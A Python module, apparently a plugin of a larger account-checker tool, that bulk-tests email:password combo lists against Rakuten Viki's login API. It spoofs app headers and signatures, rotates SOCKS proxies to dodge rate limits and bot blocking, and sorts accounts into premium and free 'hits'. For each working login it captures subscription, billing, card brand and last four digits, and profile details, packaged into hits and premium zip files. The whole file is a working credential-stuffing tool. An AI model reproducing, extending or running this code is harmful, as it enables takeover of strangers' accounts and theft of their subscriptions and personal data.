"""Rakuten Viki checker (requests-only).

Route (dummy-proven 2026-12-16, no captcha): POST
api.viki.io/v5/sessions.json?app=100004a {username,password}
with X-Viki-* app headers + local ms timestamp + random
signature/as-id -> 404 {vcode:7403,error:"Invalid username
or password"} = real wrong-password; 200 {token,user:{
subscriber,subscriptions:[code],country,email_verified,
username,name,created_at,trial_end_at},privileges}.
Follow (Bearer token): GET /v4/users/<id>/subscriptions.json
(detail: plan/expiry/renew/price/payment when present),
watchlaters + followers counts. Login rotates direct sandbox egress + owned Render
egress 18081-18085 (dummy proven direct/18081/18085;
egrees alone rate-limit after ~50 logins). Premium only on
explicit subscriber/subscription proof with no expired
detail; subscriber=false = Free; missing proof = plan
unknown, never Free. Credentials never via free proxies.
"""
from __future__ import annotations
import json, os, re, secrets, threading, time
import streamcheck as sc

SERVICE = "Viki"; EMOJI = "🎬"; CMD = "viki"; TV_CMD = "viki"
BULK_CAP = 500; BULK_CONCURRENCY = 2; GATE_START = 1
BULK_DELAY_S = 0.5
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
API = "https://api.viki.io"; APP_ID = "100004a"
_PLAN = {"37p": "Viki Pass Plus", "29p": "Viki Pass Plus",
         "23p": "Viki Pass Standard"}
def parse_viki_accounts_detailed(data, cap=BULK_CAP):
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    cleaned = []
    for line in text.splitlines():
        m = re.search(r"[^\s:|]+@[^\s:|]+\s*[:|].*$", line)
        cleaned.append(m.group(0) if m else line)
    return sc.parse_accounts_detailed("\n".join(cleaned), cap)
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
def parse_viki_cookies(data, filename=""):
    return sc.parse_cookies(data, filename,
                            session_names=("viki_token", "token"))
def extract_viki_code(text): return None

_PROXIES = [p.strip() for p in os.environ.get(
    "VIKI_PROXIES",
    "direct,socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18085,"
    "socks5h://127.0.0.1:18083,socks5h://127.0.0.1:18084,"
    "socks5h://127.0.0.1:18082").split(",") if p.strip()]
_bad_until = {}; _lock = threading.Lock(); _rr = [0]
def _proxy_order():
    now = time.time()
    with _lock:
        _rr[0] += 1
        start = _rr[0] % max(1, len(_PROXIES))
        bad = dict(_bad_until)
    ordered = _PROXIES[start:] + _PROXIES[:start]
    good = [p for p in ordered if bad.get(p, 0) <= now]
    return good or sorted(ordered, key=lambda p: bad.get(p, 0))
def _mark_bad(proxy, seconds=30):
    with _lock:
        _bad_until[proxy] = time.time() + seconds
_local = threading.local()
def _session(proxy):
    import requests as _rq
    sessions = getattr(_local, "sessions", None)
    if sessions is None:
        sessions = _local.sessions = {}
    s = sessions.get(proxy)
    if s is None:
        s = _rq.Session()
        if proxy != "direct":
            s.proxies.update({"http": proxy, "https": proxy})
            s.trust_env = False
        adapter = _rq.adapters.HTTPAdapter(pool_connections=10,
                                           pool_maxsize=10)
        s.mount("https://", adapter); s.mount("http://", adapter)
        sessions[proxy] = s
    s.cookies.clear()
    return s
def _headers(token=None):
    h = {"X-Viki-as-id": "%s-%s-%s-%s" % (
             secrets.token_hex(2), secrets.token_hex(2),
             secrets.token_hex(2), secrets.token_hex(3)),
         "Accept": "*/*", "timestamp": str(int(time.time() * 1000)),
         "X-Viki-carrier": "WIFI", "X-Viki-device-os-ver": "14.3",
         "X-Viki-app-ver": "6.16.0.5", "Accept-Language": "en-us",
         "X-Viki-manufacturer": "samsung",
         "signature": secrets.token_hex(20),
         "X-Viki-device-model": "SM-G991B",
         "X-Viki-connection-type": "WIFI",
         "User-Agent": "Viki/6.16.0.5 CFNetwork/1410 Darwin/22.3.0",
         "Content-Type": "application/json"}
    if token:
        h["authorization"] = "Bearer " + token
    return h
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()}, "token": None}
def _g(obj, *keys):
    if not isinstance(obj, dict):
        return None
    for k in keys:
        v = obj.get(k)
        if v not in (None, "", [], {}):
            return v
    return None
def _deep(obj, keys, depth=0):
    if depth > 5:
        return None
    if isinstance(obj, dict):
        for k in keys:
            if obj.get(k) not in (None, "", [], {}):
                return obj[k]
        for v in obj.values():
            r = _deep(v, keys, depth + 1)
            if r not in (None, "", [], {}):
                return r
    elif isinstance(obj, list):
        for v in obj[:5]:
            r = _deep(v, keys, depth + 1)
            if r not in (None, "", [], {}):
                return r
    return None
_SECRET_KEY = re.compile(
    r"token|password|secret|cookie|authorization|email|avatar|url|"
    r"phone|address|card_number|pan|cvv|cvc|receipt|dob|birth|"
    r"guid|uuid|image|photo", re.I)
def _extra_fields(*objs):
    out = {}
    def walk(obj, prefix="", depth=0):
        if depth > 4 or len(out) >= 80:
            return
        if isinstance(obj, dict):
            for k, v in obj.items():
                key = "%s.%s" % (prefix, k) if prefix else str(k)
                if _SECRET_KEY.search(str(k)):
                    continue
                if isinstance(v, (dict, list)):
                    walk(v, key, depth + 1)
                elif v not in (None, "", [], {}):
                    if isinstance(v, str):
                        if len(v) > 120:
                            continue
                        v = re.sub(r"[\w.+-]+@[\w-]+\.[\w.]+",
                                   "***@***", v)
                    out[key] = v
        elif isinstance(obj, list):
            for i, v in enumerate(obj[:3]):
                walk(v, "%s[%d]" % (prefix, i), depth + 1)
    for o in objs:
        walk(o)
    return out or None

def _resolve_plan(code):
    if not code:
        return None
    s = str(code)
    if s in _PLAN:
        return _PLAN[s]
    if re.match(r"^\d+[a-z]$", s):
        return "Viki Pass %s" % s.upper()
    return s

def build_capture(email, parsed, subs_resp=None, extras=None,
                  live_check=None):
    parsed = parsed if isinstance(parsed, dict) else {}
    extras = extras if isinstance(extras, dict) else {}
    u = parsed.get("user") or {}
    if not isinstance(u, dict):
        u = {}
    priv = parsed.get("privileges") or {}
    subs = u.get("subscriptions") or []
    code = subs[0] if isinstance(subs, list) and subs else (
        subs if isinstance(subs, str) else None)
    detail = None
    if isinstance(subs_resp, dict):
        arr = subs_resp.get("response") or subs_resp.get("data") or []
        if isinstance(arr, list) and arr:
            detail = arr[0]
        elif isinstance(arr, dict):
            detail = arr
        elif subs_resp:
            detail = subs_resp
    if not isinstance(detail, dict):
        detail = {}
    # /v4/users/<id>/subscriptions.json is followed channels
    # (live 2026-12-16: first item name = a channel/team), NOT
    # Viki Pass billing. Only trust it as plan detail when it
    # carries billing keys; otherwise count follows only.
    followed_count = None
    if detail and not any(k in detail for k in (
            "expires_at", "expiry", "end_date", "price", "amount",
            "plan_name", "product_name", "auto_renew",
            "payment_method", "subscription_status")):
        arr = (subs_resp.get("response") or []) \
            if isinstance(subs_resp, dict) else []
        followed_count = len(arr) if isinstance(arr, list) else None
        detail = {}
    expiry = sc.fmt_date(_deep(detail, (
        "expires_at", "expiry", "expiry_date", "end_date", "ends_at",
        "valid_until", "renewal_date", "next_billing_date",
        "current_period_end", "paid_until")))
    days = sc.days_left(expiry) if expiry else None
    status_raw = str(_deep(detail, ("status", "state",
                     "subscription_status")) or "").strip()
    subscriber = u.get("subscriber")
    expired = True if (expiry and days is not None and days < 0) or \
        status_raw.lower() in ("expired", "cancelled", "canceled",
                               "inactive", "ended") else None
    on_hold = True if status_raw.lower() in (
        "on_hold", "on hold", "past_due", "grace", "paused",
        "pending", "failed", "dunning", "hold") else None
    if expired or on_hold:
        is_premium = False
    elif subscriber is True or code or detail:
        # detail alone only counts if it carries plan/expiry/status
        is_premium = True if (subscriber is True or code or expiry
                              or status_raw) else None
    elif subscriber is False:
        is_premium = False
    else:
        is_premium = None
    plan = (_deep(detail, ("plan_name", "product_name", "name",
                           "display_name", "title"))
            or _resolve_plan(code)
            or ("Viki Pass" if subscriber is True else None))
    if isinstance(plan, dict):
        plan = _g(plan, "name", "display_name")
    trial_end = sc.fmt_date(u.get("trial_end_at"))
    trial = True if trial_end and (sc.days_left(trial_end) or -1) >= 0 \
        else None
    member_since = sc.fmt_date(u.get("created_at"))
    age = None
    if member_since:
        d = sc.days_left(member_since)
        age = -d if d is not None and d < 0 else None
    verticals = priv.get("verticals") if isinstance(priv, dict) else None
    card_raw = str(_deep(detail, ("card_number", "masked_card",
                   "last4", "card_last4", "payment_last4")) or "")
    digits = re.sub(r"\D", "", card_raw)
    last4 = digits[-4:] if len(digits) >= 4 else None
    cap = {
        "membership": (plan or "Viki Pass") if is_premium else (
            "Free" if is_premium is False else "Plan unknown"),
        "plan": plan, "plan_code": code,
        "subscription_status": status_raw or (
            "Active" if is_premium else "Expired" if expired else
            "Free" if is_premium is False else None),
        "is_premium": is_premium,
        "plan_active": True if is_premium else None,
        "plan_unknown": True if is_premium is None else None,
        "subscriber": subscriber,
        "expiry": expiry if is_premium else None,
        "days_left": days if is_premium else None,
        "start_date": sc.fmt_date(_deep(detail, (
            "start_date", "started_at", "created_at",
            "current_period_start", "purchase_date"))),
        "next_billing": sc.fmt_date(_deep(detail, (
            "next_billing_date", "renewal_date", "renews_at",
            "next_payment_date"))) if is_premium else None,
        "auto_renew": _deep(detail, ("auto_renew", "auto_renewing",
                            "will_renew", "renewable", "is_renewing")),
        "billing_cycle": _deep(detail, ("billing_cycle", "period",
                               "interval", "duration", "plan_type")),
        "on_hold": on_hold, "expired": expired,
        "cancelled": True if status_raw.lower() in (
            "cancelled", "canceled") else None,
        "trial": trial, "trial_end": trial_end,
        "price": _deep(detail, ("price", "amount", "plan_price",
                       "total", "cost")),
        "renewal_price": _deep(detail, ("renewal_price",
                               "next_amount")),
        "currency": _deep(detail, ("currency", "currency_code")),
        "payment_method": _deep(detail, ("payment_method",
                                "payment_type", "provider", "store",
                                "billing_provider", "platform")),
        "card_brand": _deep(detail, ("card_brand", "card_type",
                            "brand")),
        "card_last4": last4,
        "followed_count": followed_count,
        "subscriptions_count": len(subs) if isinstance(subs, list)
                               and subs else None,
        "username": u.get("username"), "name": u.get("name"),
        "user_id": u.get("id"),
        "email_masked": sc.mask_email(email),
        "email_verified": u.get("email_verified"),
        "country": sc.country_label(u.get("country"))
                   if u.get("country") else None,
        "language": _g(u, "language", "locale", "preferred_language"),
        "member_since": member_since, "account_age_days": age,
        "updated_at": sc.fmt_date(u.get("updated_at")),
        "last_login": sc.fmt_date(_g(u, "last_login_at", "last_seen_at")),
        "vertical": verticals[0] if isinstance(verticals, list)
                    and verticals else None,
        "watchlater_count": extras.get("watchlater_count"),
        "followers_count": extras.get("followers_count"),
        "following_count": extras.get("following_count"),
        "twofa": True if _g(u, "two_factor", "mfa_enabled") else None,
        "extra_fields": _extra_fields(u, detail, priv),
        "login_route": "api.viki.io/v5/sessions.json mail:pass",
        "live_check": live_check, "checked_at": sc.checked_at(),
    }
    out = {k: v for k, v in cap.items() if v not in (None, "", [], {})}
    out["is_premium"] = is_premium
    return out

def _login_once(proxy, email, password):
    s = _session(proxy)
    try:
        resp = s.post(API + "/v5/sessions.json?app=" + APP_ID,
                      headers=_headers(),
                      data=json.dumps({"username": email,
                                       "password": password}),
                      timeout=(10, 20))
    except Exception as exc:
        return "infra", ("network_timeout" if "timeout" in
                         type(exc).__name__.lower() else "network")
    text = resp.text or ""; low = text.lower()
    if "7403" in low or "invalid username or password" in low:
        return "wrong", None
    if resp.status_code == 429 or "too many requests" in low:
        return "infra", "rate_limited"
    if resp.status_code == 403 or "captcha" in low:
        return "infra", "bot_blocked"
    data = sc.resp_json(resp) or {}
    if resp.status_code == 200 and data.get("token"):
        return "ok", (s, data["token"], data)
    if any(w in low for w in ("two-factor", "two factor", "2fa",
                              "verification code", "otp")):
        return "twofa", data
    if any(w in low for w in ("suspended", "banned", "disabled",
                              "locked", "terminated", "blocked")):
        return "problem", data
    cls = sc.classify_error(SERVICE, resp.status_code, text)
    return "infra", cls[0] if cls else "bot_blocked"

def check_viki_account(email, password, session=None):
    last_infra = "bot_blocked"
    for proxy in _proxy_order()[:3]:
        kind, payload = _login_once(proxy, email, password)
        if kind == "wrong":
            return _fail("wrong_password",
                         "Viki username/password doesn't match.", email)
        if kind == "infra":
            last_infra = payload
            _mark_bad(proxy, 45 if payload in (
                "rate_limited", "bot_blocked") else 25)
            continue
        if kind in ("twofa", "problem"):
            cap = build_capture(email, payload, live_check=kind)
            if kind == "twofa":
                cap["twofa"] = True
            else:
                cap["problem_reason"] = "Account banned/suspended"
            return {"alive": True, "verdict": kind,
                    "detail": "Viki %s." % kind, "email": email,
                    "capture": cap, "token": None}
        s, token, parsed = payload
        uid = (parsed.get("user") or {}).get("id")
        subs_resp, extras = None, {}
        if uid:
            for name, path in (
                    ("subscriptions", "/v4/users/%s/subscriptions.json"
                     "?app=%s" % (uid, APP_ID)),
                    ("watchlaters", "/v4/users/%s/watchlaters.json"
                     "?app=%s" % (uid, APP_ID)),
                    ("followers", "/v4/users/%s/followers.json"
                     "?app=%s" % (uid, APP_ID))):
                try:
                    r = s.get(API + path, headers=_headers(token),
                              timeout=(5, 10))
                    if r.status_code != 200:
                        continue
                    data = sc.resp_json(r)
                    if name == "subscriptions":
                        subs_resp = data
                    elif isinstance(data, dict):
                        cnt = data.get("count")
                        if cnt is None and isinstance(
                                data.get("response"), list):
                            cnt = len(data["response"])
                        extras[name[:-1] + "_count" if name !=
                               "watchlaters" else
                               "watchlater_count"] = cnt
                except Exception:
                    pass
        cap = build_capture(email, parsed, subs_resp, extras,
                            "login ok")
        blob = json.dumps(parsed, default=str).lower()
        if any(w in blob for w in ('"banned": true',
                                   '"suspended": true',
                                   '"disabled": true')):
            cap["problem_reason"] = "Account banned/suspended"
            return {"alive": True, "verdict": "problem",
                    "detail": "Viki account banned/problem.",
                    "email": email, "capture": cap, "token": None}
        return {"alive": True, "verdict": "alive",
                "detail": "Viki login ok.", "email": email,
                "capture": cap, "token": None}
    if last_infra not in ("rate_limited", "bot_blocked", "captcha",
                          "network", "network_timeout", "geo_blocked"):
        last_infra = "bot_blocked"
    return _fail(last_infra,
                 "Viki login blocked/rate-limited on all egress "
                 "(retrying, not wrong password).", email)

def check_viki_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "Viki cookie check not supported; use mail:pass.")
def try_viki_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "Viki TV code login not wired."}

CAPTURE_ROWS = [("Membership", "membership"), ("Plan", "plan"),
 ( "Plan code", "plan_code"), ("Status", "subscription_status"),
 ("Premium", "is_premium"), ("Plan active", "plan_active"),
 ("Subscriber", "subscriber"), ("Expiry", "expiry"),
 ("Days left", "days_left"), ("Start date", "start_date"),
 ("Next billing", "next_billing"), ("Auto-renew", "auto_renew"),
 ("Billing cycle", "billing_cycle"), ("On Hold", "on_hold"),
 ("Expired", "expired"), ("Cancelled", "cancelled"),
 ("Trial", "trial"), ("Trial end", "trial_end"),
 ("Price", "price"), ("Renewal price", "renewal_price"),
 ("Currency", "currency"), ("Payment", "payment_method"),
 ("Card brand", "card_brand"), ("Card last4", "card_last4"),
 ("Subscriptions", "subscriptions_count"),
 ("Followed channels", "followed_count"),
 ("Username", "username"), ("Name", "name"),
 ("User ID", "user_id"), ("Email", "email_masked"),
 ("Email verified", "email_verified"), ("Country", "country"),
 ("Language", "language"), ("Member since", "member_since"),
 ("Account age days", "account_age_days"),
 ("Updated", "updated_at"), ("Last login", "last_login"),
 ("Vertical", "vertical"), ("Watchlater", "watchlater_count"),
 ("Followers", "followers_count"), ("Following", "following_count"),
 ("2FA", "twofa"), ("Login route", "login_route"),
 ("Live check", "live_check"), ("Checked at", "checked_at")]
_FREE_NA = {"expiry", "days_left", "next_billing", "auto_renew",
            "billing_cycle", "on_hold", "trial", "price"}
_GROUPS = [("Plan", "crown", "👑",
            ("membership", "plan", "plan_code",
             "subscription_status", "is_premium", "plan_active",
             "subscriber", "expiry", "days_left", "start_date",
             "next_billing", "auto_renew", "billing_cycle",
             "on_hold", "expired", "cancelled", "trial",
             "trial_end", "subscriptions_count", "followed_count")),
 ( "Payment", "card", "💳",
  ("price", "renewal_price", "currency", "payment_method",
   "card_brand", "card_last4")),
 ("Account", "user", "👤",
  ("username", "name", "user_id", "email_masked",
   "email_verified", "country", "language", "member_since",
   "account_age_days", "updated_at", "last_login", "vertical",
   "watchlater_count", "followers_count", "following_count",
   "twofa")),
 ("Check", "key", "🔑", ("login_route", "live_check", "checked_at"))]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_viki_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS,
                          _FREE_NA, footer)
def format_viki_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_viki_progress(done, total, hits=0, premium=0, free=0,
                        failed=0, stage="checking", skipped=0,
                        elapsed_s=None, last_hits=None, bad=None,
                        errors=None, on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits, premium,
                              free, failed, stage, skipped,
                              elapsed_s=elapsed_s, last_hits=last_hits,
                              bad=bad, errors=errors, on_hold=on_hold,
                              expired=expired)
def format_viki_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total, meta,
                             stopped)
def render_results_file(results, source_name="", meta=None, stopped=None,
                        total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                             source_name, meta, stopped, total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                        source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                                source_name)
